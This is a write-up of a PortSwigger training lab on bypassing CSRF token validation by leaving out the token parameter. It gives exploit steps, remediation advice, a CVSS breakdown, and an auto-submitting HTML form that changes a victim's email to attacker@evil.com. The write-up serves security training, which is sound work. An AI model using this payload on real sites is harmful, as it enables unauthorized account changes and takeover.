# Title: CSRF Token Validation Bypass — Token Validation Depends on Token Being Present

**Lab URL:** https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-token-being-present

## Description

The application's email change functionality validates the CSRF token when it is present in the request. However, if the `csrf` parameter is entirely omitted from the request, the server skips validation and processes the request normally. An attacker can exploit this by crafting a CSRF payload that simply does not include the CSRF token parameter.

## Steps to Exploit

1. Log in with the provided credentials (`wiener:peter`).
2. Navigate to the account page and observe the email change functionality.
3. Intercept the email change request in Burp Suite — observe the `csrf` parameter.
4. Remove the `csrf` parameter entirely and resend the request — observe the server accepts it.
5. Go to the exploit server and create a CSRF payload that omits the `csrf` parameter.
6. Click **Deliver exploit to victim**.
7. Observe that the victim's email address is changed.

## Proof of Concept

**Malicious HTML page (no csrf parameter):**

```html
<form method="POST" action="https://TARGET.web-security-academy.net/my-account/change-email">
    <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>
    document.forms[0].submit();
</script>
```

Note: The form intentionally does **not** include a `csrf` input field. The server processes the request without validation.

## Impact

- Complete bypass of CSRF token protection.
- Unauthorized modification of user account settings.
- Account takeover via email change followed by password reset.
- Undermines the application's CSRF defense mechanism.

## Mitigation / Remediation

1. Reject requests that are missing the CSRF token parameter entirely.
2. Treat the absence of a CSRF token as a validation failure, not a skip condition.
3. Set `SameSite=Strict` or `SameSite=Lax` on session cookies as defense in depth.
4. Validate the `Origin` and `Referer` headers on state-changing requests.

## CVSS Score

**CVSS v3.1 Score: 6.5 (Medium)**

**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`

### CVSS Justification

| Metric | Value | Rationale |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via a crafted web page |
| Attack Complexity | Low | Simply omitting the CSRF parameter bypasses protection |
| Privileges Required | None | Attacker does not need an account |
| User Interaction | Required | Victim must visit the malicious page while logged in |
| Scope | Unchanged | Impact remains within the application |
| Confidentiality Impact | None | No data is disclosed |
| Integrity Impact | High | Victim's account email is changed without consent |
| Availability Impact | None | No service disruption |
